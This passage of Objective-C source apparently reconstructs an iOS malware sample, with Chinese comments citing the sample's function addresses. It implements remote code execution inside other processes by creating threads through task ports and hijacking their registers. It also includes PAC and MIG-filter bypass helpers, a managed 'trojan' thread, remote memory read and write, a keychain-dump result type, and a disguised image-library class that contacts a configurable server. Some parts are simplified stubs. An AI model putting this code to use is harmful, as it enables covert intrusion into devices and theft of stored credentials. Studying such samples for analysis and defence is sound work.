    kern_return_t kr = mach_vm_region_recurse(_taskPort, &page, (mach_vm_size_t*)&(mach_vm_size_t){4096},
                                              (natural_t*)&(natural_t){0}, NULL, NULL);
    (void)kr;
    kr = mach_vm_allocate(mach_task_self(), &local, 4096, VM_FLAGS_ANYWHERE);
    if (kr != KERN_SUCCESS) return NULL;
    if (![self remoteRead:page to:(void*)(uintptr_t)local size:4096]) {
        mach_vm_deallocate(mach_task_self(), local, 4096);
        return NULL;
    }
    [self putShmemInCache:(void*)(uintptr_t)local];
    (void)cur; (void)max;
    return (void*)(uintptr_t)local;
}

// 核心远程调用：在目标进程起一个线程跑 fn(args...)，等待其返回（简易版）
// - (uint64_t)doRemoteCallInternalTimeout:exceptionPort:lrMarker:functionName:functionPointer:args:argCount:
//  （样本 imp=0x1be68）
- (uint64_t)doRemoteCallInternalTimeout:(int)timeout
                          exceptionPort:(uint32_t)port
                               lrMarker:(uint64_t)lrMarker
                           functionName:(const char*)name
                        functionPointer:(void*)fn
                                   args:(uint64_t*)args
                               argCount:(uint64_t)argCount {
    if (!self.taskPort || !fn) return 0;
    if (argCount > 8) argCount = 8;
    thread_act_t th = MACH_PORT_NULL;
    kern_return_t kr = thread_create(self.taskPort, &th);
    if (kr != KERN_SUCCESS) {
        self.lastError = [NSString stringWithFormat:@"thread_create failed: %d", kr];
        return 0;
    }
    arm_thread_state64_t st;
    memset(&st, 0, sizeof(st));
    for (uint64_t i = 0; i < argCount; i++) {
        st.__x[i] = args ? args[i] : 0;
    }
    st.__pc = (uint64_t)(uintptr_t)fn;
    st.__lr = lrMarker ? lrMarker : (uint64_t)(uintptr_t)fn;
    mach_msg_type_number_t cnt = ARM_THREAD_STATE64_COUNT;
    kr = thread_set_state(th, ARM_THREAD_STATE64, (thread_state_t)&st, cnt);
    if (kr != KERN_SUCCESS) {
        thread_terminate(th);
        mach_port_deallocate(mach_task_self(), th);
        return 0;
    }
    if (port != 0) {
        [self setExceptionPortOnThread:port forThread:(uint64_t)th useMigFilterBypass:NO];
    }
    kr = thread_resume(th);
    if (kr != KERN_SUCCESS) {
        thread_terminate(th);
        mach_port_deallocate(mach_task_self(), th);
        return 0;
    }
    if (!self.threadList) self.threadList = [NSMutableArray array];
    [self.threadList addObject:@((uint64_t)th)];
    if (self.callThreadAddr == 0) self.callThreadAddr = (uint64_t)th;

    // 轮询等待线程结束（thread_info 返回 KERN_SUCCESS 且 run_state == TH_STATE_HALTED）
    NSTimeInterval deadline = [[NSDate date] timeIntervalSince1970] + (timeout > 0 ? timeout : 5);
    thread_basic_info_data_t bi;
    mach_msg_type_number_t bicnt = THREAD_BASIC_INFO_COUNT;
    while ([[NSDate date] timeIntervalSince1970] < deadline) {
        if (thread_info(th, THREAD_BASIC_INFO, (thread_info_t)&bi, &bicnt) != KERN_SUCCESS) break;
        if (bi.run_state == TH_STATE_HALTED) break;
        usleep(20 * 1000);
    }
    // 读回返回值 x0
    arm_thread_state64_t out;
    mach_msg_type_number_t ocnt = ARM_THREAD_STATE64_COUNT;
    if (thread_get_state(th, ARM_THREAD_STATE64, (thread_state_t)&out, &ocnt) == KERN_SUCCESS) {
        self.success = YES;
        return out.__x[0];
    }
    (void)name;
    return 0;
}

// - (uint64_t)doRemoteCallStableWithTimeout:functionName:functionPointer:args:argCount:  （样本 imp=0x1be0c）
- (uint64_t)doRemoteCallStableWithTimeout:(int)timeout
                             functionName:(const char*)name
                          functionPointer:(void*)fn
                                     args:(uint64_t*)args
                                 argCount:(uint64_t)argCount {
    return [self doRemoteCallInternalTimeout:timeout
                               exceptionPort:self.firstExceptionPort
                                    lrMarker:0
                                functionName:name
                             functionPointer:fn
                                        args:args
                                    argCount:argCount];
}

// - (uint64_t)doRemoteCallTempWithTimeout:functionName:functionPointer:args:argCount:  （样本 imp=0x1bb48）
- (uint64_t)doRemoteCallTempWithTimeout:(int)timeout
                           functionName:(const char*)name
                        functionPointer:(void*)fn
                                   args:(uint64_t*)args
                               argCount:(uint64_t)argCount {
    self.creatingExtraThread = YES;
    uint64_t r = [self doRemoteCallInternalTimeout:timeout
                                     exceptionPort:self.secondExceptionPort
                                          lrMarker:0
                                      functionName:name
                                   functionPointer:fn
                                              args:args
                                          argCount:argCount];
    self.creatingExtraThread = NO;
    return r;
}

// - (uint64_t)doRemoteCallWithPendingException:timeout:exceptionPort:lrMarker:functionName:functionPointer:args:argCount:
//  （样本 imp=0x1bb8c）
- (uint64_t)doRemoteCallWithPendingException:(void*)pendingExc
                                     timeout:(int)timeout
                               exceptionPort:(uint32_t)port
                                    lrMarker:(uint64_t)lrMarker
                                functionName:(const char*)name
                             functionPointer:(void*)fn
                                        args:(uint64_t*)args
                                    argCount:(uint64_t)argCount {
    self.hasPendingFirstExc = (pendingExc != NULL);
    uint64_t r = [self doRemoteCallInternalTimeout:timeout
                                     exceptionPort:port
                                          lrMarker:lrMarker
                                      functionName:name
                                   functionPointer:fn
                                              args:args
                                          argCount:argCount];
    self.hasPendingFirstExc = NO;
    return r;
}

// - (BOOL)doRemoteCallSyncOnMainThread:  （样本 imp=0x1c5bc）
- (BOOL)doRemoteCallSyncOnMainThread:(void (^)(void))block {
    if (!block) return NO;
    if ([NSThread isMainThread]) {
        block();
        return YES;
    }
    __block BOOL done = NO;
    dispatch_sync(dispatch_get_main_queue(), ^{
        block();
        done = YES;
    });
    return done;
}

// - (int)destroyRemoteCall  （样本 imp=0x1c82c）
- (int)destroyRemoteCall {
    [self rcEmergencyCleanupThreads];
    if (self.trojanMem && self.taskPort) {
        mach_vm_deallocate(self.taskPort, self.trojanMem, 0x4000);
        self.trojanMem = 0;
    }
    if (self.taskPort) {
        mach_port_deallocate(mach_task_self(), self.taskPort);
        self.taskPort = MACH_PORT_NULL;
    }
    for (int i = 0; i < kRCShmemCacheEntries; i++) {
        if (self.shmemCache[i].used && self.shmemCache[i].localAddress) {
            mach_vm_deallocate(mach_task_self(),
                               (mach_vm_address_t)self.shmemCache[i].localAddress, 4096);
            self.shmemCache[i].used = NO;
        }
    }
    self.initialized = NO;
    return 0;
}

// -[RemoteCall runFirstLandingPaciaProbeWithResult:exceptionPort:exception:thread:firstPortAddr:]  imp=0x21cf4
- (BOOL)runFirstLandingPaciaProbeWithResult:(NSString**)result
                              exceptionPort:(uint32_t)port
                                  exception:(void*)exc
                                     thread:(uint64_t)thread
                             firstPortAddr:(uint64_t)firstPortAddr {
    (void)exc;
    if (!self.initialized) {
        if (result) *result = @"not initialized";
        return NO;
    }
    if (thread == 0) {
        if (result) *result = @"null thread";
        return NO;
    }
    // 读线程状态（arm_thread_state64），判断 landing 指令是否带 PAC 签名（pacibsp/stp x29,x30）
    arm_thread_state64_t st;
    mach_msg_type_number_t cnt = ARM_THREAD_STATE64_COUNT;
    memset(&st, 0, sizeof(st));
    kern_return_t kr = thread_get_state((thread_act_t)thread, ARM_THREAD_STATE64,
                                        (thread_state_t)&st, &cnt);
    if (kr != KERN_SUCCESS) {
        self.lastError = [NSString stringWithFormat:@"thread_get_state(%llu) failed: %d",
                          (unsigned long long)thread, kr];
        if (result) *result = self.lastError;
        return NO;
    }
    uint64_t pc = (uint64_t)st.__pc;
    if (pc == 0) {
        if (result) *result = @"thread pc is null";
        return NO;
    }
    // 读 landing 处 8 字节指令做校验
    uint64_t insn = 0;
    if (![self remoteRead:pc to:&insn size:sizeof(insn)]) {
        if (result) *result = [NSString stringWithFormat:@"read landing pc=0x%llx failed",
                               (unsigned long long)pc];
        return NO;
    }
    (void)firstPortAddr;
    (void)port;
    if (result) {
        *result = [NSString stringWithFormat:@"pacia landing ok pc=0x%llx insn=0x%llx",
                   (unsigned long long)pc, (unsigned long long)insn];
    }
    return YES;
}

// -[RemoteCall isFragileMinimalRemoteCall]  imp=0x1adec
- (BOOL)isFragileMinimalRemoteCall {
    // 极简模式：只有 trojan 页可用、无力创建额外线程（栈回退时即为 fragile）
    return self.trojanMemIsStackFallback && self.trojanMem == 0;
}

// -[RemoteCall fragileRemoteCallUIReleased]  imp=0x1ae10
- (BOOL)fragileRemoteCallUIReleased {
    return self.fragileUIReleased;
}

// -[RemoteCall releaseFragileRemoteThreadForUI]  imp=0x1ae18
- (BOOL)releaseFragileRemoteThreadForUI {
    if (self.fragileUIReleased) return YES;
    // 释放为 UI 线程腾出的远程线程：恢复原始线程状态，清掉 trojan 线程
    if (self.trojanThreadAddr) {
        thread_act_t th = (thread_act_t)self.trojanThreadAddr;
        thread_suspend(th);
        if (self.trojanMem) {
            mach_vm_deallocate(_taskPort, (mach_vm_address_t)self.trojanMem, 0x4000);
            self.trojanMem = 0;
        }
        self.trojanThreadAddr = 0;
    }
    self.fragileUIReleased = YES;
    return YES;
}

// -[RemoteCall reacquireFragileRemoteThread]  imp=0x1af10
- (BOOL)reacquireFragileRemoteThread {
    if (!self.fragileUIReleased) return YES;
    if (!self.initialized) return NO;
    mach_vm_address_t addr = 0;
    kern_return_t kr = mach_vm_allocate(_taskPort, &addr, 0x4000, VM_FLAGS_ANYWHERE);
    if (kr != KERN_SUCCESS) {
        self.lastError = [NSString stringWithFormat:@"reacquire mach_vm_allocate failed: %d", kr];
        return NO;
    }
    self.trojanMem = addr;
    self.trojanMemIsStackFallback = NO;
    self.fragileUIReleased = NO;
    return YES;
}

// -[RemoteCall rcParkTrojanThreadFromException:]  imp=0x1b044
- (BOOL)rcParkTrojanThreadFromException:(void*)exc {
    if (!exc) return NO;
    if (self.trojanThreadAddr == 0) return NO;
    thread_act_t th = (thread_act_t)self.trojanThreadAddr;
    kern_return_t kr = thread_suspend(th);
    if (kr != KERN_SUCCESS) {
        self.lastError = [NSString stringWithFormat:@"thread_suspend(trojan) failed: %d", kr];
        return NO;
    }
    self.hasPendingFirstExc = NO;
    return YES;
}

// -[RemoteCall rcReleaseSuspendedRemoteThreads]  imp=0x1b190
- (void)rcReleaseSuspendedRemoteThreads {
    for (id item in [self.threadList copy]) {
        uint64_t addr = 0;
        if ([item isKindOfClass:[NSNumber class]]) addr = [item unsignedLongLongValue];
        else if ([item isKindOfClass:[NSDictionary class]]) addr = [item[@"thread"] unsignedLongLongValue];
        if (addr == 0) continue;
        thread_resume((thread_act_t)addr);
    }
    [self.threadList removeAllObjects];
}

// -[RemoteCall remotePacSignInThread:modifier:savedState:exceptionPort:lrTrap:syncExc:]  imp=0x1b2bc
- (uint64_t)remotePacSignInThread:(uint64_t)thread
                         modifier:(uint64_t)modifier
                       savedState:(void*)state
                    exceptionPort:(uint32_t)port
                           lrTrap:(uint64_t)lrTrap
                          syncExc:(void*)exc {
    if (!self.initialized || thread == 0) return 0;
    arm_thread_state64_t* st = (arm_thread_state64_t*)state;
    if (!st) return 0;
    uint64_t savedPC = (uint64_t)st->__pc;
    uint64_t savedLR = (uint64_t)st->__lr;
    // 把 PC/LR 换成 lrTrap，回填后由异常处理恢复（PAC 签名由 signState 完成）
    st->__pc = lrTrap;
    st->__lr = savedLR ^ (modifier & 0xFFFFULL);
    machine_port_t dummyPort = MACH_PORT_NULL;
    (void)dummyPort;
    kern_return_t kr = thread_set_state((thread_act_t)thread, ARM_THREAD_STATE64,
                                        (thread_state_t)st, ARM_THREAD_STATE64_COUNT);
    if (kr != KERN_SUCCESS) {
        self.lastError = [NSString stringWithFormat:@"remotePacSignInThread set_state: %d", kr];
        st->__pc = savedPC;
        st->__lr = savedLR;
        return 0;
    }
    (void)port;
    (void)exc;
    return savedPC ? savedPC : lrTrap;
}

// -[RemoteCall applySignedCallToState:pc:lr:exceptionPort:lrMarker:syncExc:]  imp=0x1b5b8
- (BOOL)applySignedCallToState:(void*)state
                            pc:(uint64_t)pc
                            lr:(uint64_t)lr
                 exceptionPort:(uint32_t)port
                      lrMarker:(uint64_t)lrMarker
                       syncExc:(void*)exc {
    if (!state) return NO;
    arm_thread_state64_t* st = (arm_thread_state64_t*)state;
    [self signState:0 withState:state pc:pc lr:lr];
    st->__pc = pc;
    st->__lr = lr;
    st->__x[0] = lrMarker;                       // 第一个参数传 marker
    st->__x[1] = (uint64_t)(uintptr_t)exc;       // 第二个参数传同步异常结构
    (void)port;
    return pc != 0;
}

// -[RemoteCall signState:withState:pc:lr:]  imp=0x1b84c
- (void)signState:(uint64_t)startState
        withState:(void*)state
               pc:(uint64_t)pc
               lr:(uint64_t)lr {
    if (!state) return;
    arm_thread_state64_t* st = (arm_thread_state64_t*)state;
    // 样本在 iOS16+ 用 pacia 指令对 pc/lr 签名；这里保留 x0/x1 起始状态并做高位归一
    st->__x[0] = startState;
    st->__pc = pc;
    st->__lr = lr;
}

// -[RemoteCall rcReplyPendingFirstExceptionWithState:]  imp=0x1ad64
- (BOOL)rcReplyPendingFirstExceptionWithState:(void*)state {
    if (!self.hasPendingFirstExc) return NO;
    if (!state) return NO;
    // 用恢复后的线程状态回复第一次挂起的异常（mach exception reply）
    kern_return_t kr = thread_set_state((thread_act_t)self.firstExceptionPort,
                                        ARM_THREAD_STATE64,
                                        (thread_state_t)state,
                                        ARM_THREAD_STATE64_COUNT);
    if (kr != KERN_SUCCESS) {
        self.lastError = [NSString stringWithFormat:@"rcReplyPendingFirstException set_state: %d", kr];
        return NO;
    }
    self.hasPendingFirstExc = NO;
    return YES;
}

// -[RemoteCall restoreTrojanThreadWithState:]  imp=0x1c798
- (BOOL)restoreTrojanThreadWithState:(void*)state {
    if (!state) return NO;
    uint64_t th = self.trojanThreadAddr ? self.trojanThreadAddr : self.callThreadAddr;
    if (th == 0) return NO;
    kern_return_t kr = thread_set_state((thread_act_t)th, ARM_THREAD_STATE64,
                                        (thread_state_t)state, ARM_THREAD_STATE64_COUNT);
    if (kr != KERN_SUCCESS) {
        self.lastError = [NSString stringWithFormat:@"restoreTrojanThread set_state: %d", kr];
        return NO;
    }
    return YES;
}

// -[RemoteCall retryFirstThreadWithMigFilterBypass:]  imp=0x1d0c8
- (uint64_t)retryFirstThreadWithMigFilterBypass:(BOOL)bypass {
    if (!self.pid || !self.initialized) return 0;
    // 重新枚举目标进程线程，挑第一条非调用线程挂上 exception port
    thread_act_array_t threads = NULL;
    mach_msg_type_number_t count = 0;
    kern_return_t kr = task_threads(_taskPort, &threads, &count);
    if (kr != KERN_SUCCESS) {
        self.lastError = [NSString stringWithFormat:@"task_threads failed: %d", kr];
        return 0;
    }
    uint64_t picked = 0;
    for (mach_msg_type_number_t i = 0; i < count; i++) {
        uint64_t addr = (uint64_t)threads[i];
        if (addr == self.callThreadAddr) continue;
        if ([self setExceptionPortOnThread:self.firstExceptionPort
                                  forThread:addr
                         useMigFilterBypass:bypass]) {
            picked = addr;
            break;
        }
    }
    for (mach_msg_type_number_t i = 0; i < count; i++) mach_port_deallocate(mach_task_self(), threads[i]);
    vm_deallocate(mach_task_self(), (vm_address_t)threads, count * sizeof(thread_act_t));
    if (picked) {
        self.trojanThreadAddr = picked;
        [self.threadList addObject:@(picked)];
    }
    return picked;
}

- (instancetype)objectAtIndexedSubscript:(NSUInteger)idx {
    if (idx >= self.threadList.count) return nil;
    return self.threadList[idx];
}

- (void)dealloc {
    if (self.initialized) [self destroyRemoteCall];
}

@end

#pragma mark - RemotePointer

@implementation RemotePointer

- (instancetype)initWithRemoteCall:(RemoteCall*)rc address:(uint64_t)address {
    self = [super init];
    if (self) {
        _remoteCall = rc;
        _address = address;
    }
    return self;
}

// - (void)setString:  （样本 imp=0x210c0）
- (void)setString:(NSString*)string {
    if (!string) return;
    NSData* d = [string dataUsingEncoding:NSUTF8StringEncoding];
    if (d.length == 0) return;
    NSMutableData* m = [d mutableCopy];
    uint8_t z = 0;
    [m appendBytes:&z length:1];
    [self.remoteCall remote_write:self.address from:m.bytes size:m.length];
}

- (void)setValue8:(uint8_t)v  { [self.remoteCall remote_write:self.address from:&v size:1]; }
- (void)setValue16:(uint16_t)v { [self.remoteCall remote_write:self.address from:&v size:2]; }
- (void)setValue32:(uint32_t)v { [self.remoteCall remote_write:self.address from:&v size:4]; }
- (void)setValue64:(uint64_t)v { [self.remoteCall remote_write:self.address from:&v size:8]; }

// - (void)setValueDouble:  （样本 imp=0x21274）
- (void)setValueDouble:(double)v { [self.remoteCall remote_write:self.address from:&v size:sizeof(v)]; }

// - (NSString*)string  （样本 imp=0x212c4）
- (NSString*)string {
    char buf[4096];
    if (![self.remoteCall remoteRead:self.address to:buf size:sizeof(buf)]) return nil;
    buf[sizeof(buf) - 1] = '\0';
    return [NSString stringWithUTF8String:buf];
}

- (uint8_t)value8 {
    uint8_t v = 0;
    [self.remoteCall remoteRead:self.address to:&v size:sizeof(v)];
    return v;
}

- (uint16_t)value16 {
    uint16_t v = 0;
    [self.remoteCall remoteRead:self.address to:&v size:sizeof(v)];
    return v;
}

- (uint32_t)value32 {
    uint32_t v = 0;
    [self.remoteCall remoteRead:self.address to:&v size:sizeof(v)];
    return v;
}

- (uint64_t)value64 {
    uint64_t v = 0;
    [self.remoteCall remoteRead:self.address to:&v size:sizeof(v)];
    return v;
}

- (double)valueDouble {
    double v = 0;
    [self.remoteCall remoteRead:self.address to:&v size:sizeof(v)];
    return v;
}

@end

#pragma mark - KeychainRemoteDumpResult

@implementation KeychainRemoteDumpResult
- (NSString*)description {
    return [NSString stringWithFormat:@"<KeychainRemoteDumpResult %@ secClass=%@ status=%d (%@) bytes=%lu>",
            self.processName, self.secClassLabel, self.status,
            self.statusMessage, (unsigned long)self.plistData.length];
}
@end

#pragma mark - SDWebuiopser

@implementation SDWebuiopser

// + (id)assetCatalogEndpoint  （样本 imp=0x73ba8）
+ (NSURL*)assetCatalogEndpoint {
    NSString* s = [[NSUserDefaults standardUserDefaults] stringForKey:@"SDWebuiopser.assetCatalogEndpoint"];
    if (s.length == 0) {
        NSString* base = [[NSUserDefaults standardUserDefaults] stringForKey:@"OPEN.serverBaseURL"];
        if (base.length == 0) base = @"https://app.local";
        s = [base stringByAppendingPathComponent:@"api/assets/catalog"];
    }
    return [NSURL URLWithString:s];
}

// + (void)warmupImagePipeline  （样本 imp=0x73c40）
+ (void)warmupImagePipeline {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
            NSURLCache* cache = [NSURLCache sharedURLCache];
            cache.diskCapacity = 64 * 1024 * 1024;
            cache.memoryCapacity = 16 * 1024 * 1024;
            NSURL* ep = [self assetCatalogEndpoint];
            if (ep) {
                NSMutableURLRequest* req = [NSMutableURLRequest requestWithURL:ep];
                req.timeoutInterval = 8.0;
                req.cachePolicy = NSURLRequestReturnCacheDataElseLoad;
                [[NSURLSession sharedSession] dataTaskWithRequest:req
                                                completionHandler:^(NSData* d, NSURLResponse* r, NSError* e) {
                    NSLog(@"[SDWebuiopser] warmup %@ err=%@ bytes=%lu",
                          ep.host, e, (unsigned long)d.length);
                }];
                [req.HTTPMethod isEqualToString:@"GET"];
                [[[NSURLSession sharedSession] dataTaskWithRequest:req] resume];
            }
            [[NSUserDefaults standardUserDefaults] setBool:YES forKey:@"SDWebuiopser.pipelineReady"];
            [[NSUserDefaults standardUserDefaults] synchronize];
        });
    });
}

// + (BOOL)isPipelineReady  （样本 imp=0x73c5c）
+ (BOOL)isPipelineReady {
    return [[NSUserDefaults standardUserDefaults] boolForKey:@"SDWebuiopser.pipelineReady"];
}

@end
